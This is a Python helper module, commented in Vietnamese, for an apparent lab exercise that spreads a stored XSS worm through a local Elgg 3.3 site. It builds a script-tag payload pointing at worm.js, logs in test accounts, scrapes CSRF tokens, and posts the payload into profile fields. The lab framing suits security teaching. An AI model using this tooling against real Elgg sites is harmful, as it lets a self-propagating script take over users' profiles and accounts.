#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Cấu hình và tiện ích HTTP dùng chung cho module `experiments/worm_live`.

Một nguồn sự thật duy nhất là `worm_payload/worm.js`: các hằng LAB_HOST,
ATTACKER_GUID, HACK_MSG, WORM_URL được đọc trực tiếp từ file đó, nhờ vậy chỉ cần
sửa worm.js là bộ tool bám theo.

Không lưu mật khẩu trong file: mật khẩu lab lấy từ biến môi trường
LAB_PASSWORD (mật khẩu thử nghiệm của bốn tài khoản không-admin).
"""

import os
import re
import sys
from pathlib import Path

import requests

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

MODULE_DIR = Path(__file__).resolve().parent.parent
WORM_JS = MODULE_DIR / "worm_payload" / "worm.js"

BASE_URL = os.environ.get("LAB_URL", "http://elgg-lab.test:8081").rstrip("/")


def _read_js_const(name):
    text = WORM_JS.read_text(encoding="utf-8")
    match = re.search(r'var\s+%s\s*=\s*(?:"([^"]*)"|(\d+))\s*;' % re.escape(name), text)
    if not match:
        raise RuntimeError("Không đọc được hằng %s trong %s" % (name, WORM_JS))
    return match.group(1) if match.group(1) is not None else int(match.group(2))


def _read_hack_msg():
    """Đọc HACK_MSG từ worm.js.

    Hỗ trợ cả dạng chuỗi cố định (`var HACK_MSG = "..."`) và dạng nối với MSV
    (`var HACK_MSG = "..." + MSV`), để bộ tool không phụ thuộc vào việc worm.js
    còn hằng MSV hay không.
    """
    text = WORM_JS.read_text(encoding="utf-8")
    literal = re.search(r'var\s+HACK_MSG\s*=\s*"((?:[^"\\]|\\.)*)"\s*;', text)
    if literal:
        return literal.group(1).replace('\\"', '"').replace("\\\\", "\\")
    concat = re.search(r'var\s+HACK_MSG\s*=\s*"([^"]*)"\s*\+\s*MSV\s*;', text)
    msv = re.search(r'var\s+MSV\s*=\s*"([^"]*)"\s*;', text)
    if concat and msv:
        return concat.group(1) + msv.group(1)
    raise RuntimeError("Không đọc được HACK_MSG trong %s" % WORM_JS)


LAB_HOST = _read_js_const("LAB_HOST")
ATTACKER_GUID = int(_read_js_const("ATTACKER_GUID"))
WORM_URL = _read_js_const("WORM_URL")

# Elgg 3.3 dùng đúng tên trường này trong action profile/edit.
PAYLOAD = '<script src="%s"></script>' % WORM_URL
HACK_MSG = _read_hack_msg()

ACCOUNT_BY_GUID = {
    49: "lab_admin",
    56: "student_one",
    57: "student_two",
    58: "reviewer",
    59: "observer",
}

# Giá trị Brief Description chuẩn theo image_mysql/elgg.sql.
SEED_BRIEF = {
    "student_one": "Hồ sơ học viên số một",
    "student_two": "Hồ sơ học viên số hai",
    "reviewer": "Hồ sơ người đánh giá",
    "observer": "Hồ sơ người quan sát",
}


def fail(message):
    sys.exit("[-] " + message)


if ATTACKER_GUID not in ACCOUNT_BY_GUID:
    fail("ATTACKER_GUID=%s không có trong bảng tài khoản của lab." % ATTACKER_GUID)

if ATTACKER_GUID == 49:
    fail("Module chỉ hỗ trợ tài khoản tấn công không-admin (49 dùng mật khẩu riêng).")

ATTACKER = {"username": ACCOUNT_BY_GUID[ATTACKER_GUID], "guid": ATTACKER_GUID}

VICTIMS = tuple(
    {"username": username, "guid": guid}
    for guid, username in sorted(ACCOUNT_BY_GUID.items())
    if guid not in (49, ATTACKER_GUID)
)

ACCOUNTS = (ATTACKER,) + VICTIMS


def lab_password():
    value = os.environ.get("LAB_PASSWORD")
    if not value:
        fail(
            "Thiếu biến môi trường LAB_PASSWORD.\n"
            "    PowerShell:  $env:LAB_PASSWORD = '<mật khẩu thử nghiệm>'\n"
            "    Đây là mật khẩu của bốn tài khoản không-admin (cùng một hash trong .env)."
        )
    return value


def session():
    value = requests.Session()
    value.headers["User-Agent"] = "xss-lab-worm-live/1.0 (lab only)"
    return value


def hidden_value(html, name):
    """Đọc value của input ẩn, không phụ thuộc thứ tự thuộc tính name/value."""
    tag = re.search(r'<input[^>]*name="%s"[^>]*>' % re.escape(name), html)
    if not tag:
        return None
    match = re.search(r'value="([^"]*)"', tag.group(0))
    return match.group(1) if match else None


def profile_edit_context(s, username):
    """Mở trang sửa hồ sơ, trả về token/guid hoặc None nếu chưa đăng nhập."""
    r = s.get(BASE_URL + "/profile/%s/edit" % username, timeout=15)
    if r.status_code != 200 or 'name="briefdescription"' not in r.text:
        return None
    ts = hidden_value(r.text, "__elgg_ts")
    token = hidden_value(r.text, "__elgg_token")
    guid = hidden_value(r.text, "guid")
    if not ts or not token or not guid:
        return None
    return {"ts": ts, "token": token, "guid": guid}


def login(s, username):
    r = s.get(BASE_URL + "/login", timeout=15)
    r.raise_for_status()
    ts = hidden_value(r.text, "__elgg_ts")
    token = hidden_value(r.text, "__elgg_token")
    if not ts or not token:
        fail("Không đọc được __elgg_ts/__elgg_token trên trang /login.")

    r = s.post(
        BASE_URL + "/action/login",
        data={
            "__elgg_ts": ts,
            "__elgg_token": token,
            "username": username,
            "password": lab_password(),
            "persistent": "0",
        },
        timeout=15,
    )
    r.raise_for_status()

    if profile_edit_context(s, username) is None:
        fail("Đăng nhập thất bại cho %s — kiểm tra LAB_PASSWORD và tài khoản." % username)


def submit_profile(s, context, briefdescription, description):
    """Gửi action profile/edit.

    description=None nghĩa là KHÔNG gửi trường About me (Elgg chỉ cập nhật
    trường nào thực sự có mặt trong request).
    """
    data = {
        "guid": context["guid"],
        "briefdescription": briefdescription,
        "accesslevel[briefdescription]": "2",
        "__elgg_ts": context["ts"],
        "__elgg_token": context["token"],
    }
    if description is not None:
        data["description"] = description
        data["accesslevel[description]"] = "2"

    r = s.post(BASE_URL + "/action/profile/edit", data=data, timeout=15)
    r.raise_for_status()
    return r


def remove_friend(s, context, friend_guid):
    url = "%s/action/friends/remove?friend=%s&__elgg_ts=%s&__elgg_token=%s" % (
        BASE_URL,
        friend_guid,
        context["ts"],
        context["token"],
    )
    r = s.get(url, timeout=15)
    r.raise_for_status()
    return r


def fetch_profile(s, username):
    r = s.get(BASE_URL + "/profile/%s" % username, timeout=15)
    r.raise_for_status()
    return r.text


def fetch_friends(s, username):
    r = s.get(BASE_URL + "/friends/%s" % username, timeout=15)
    r.raise_for_status()
    return r.text
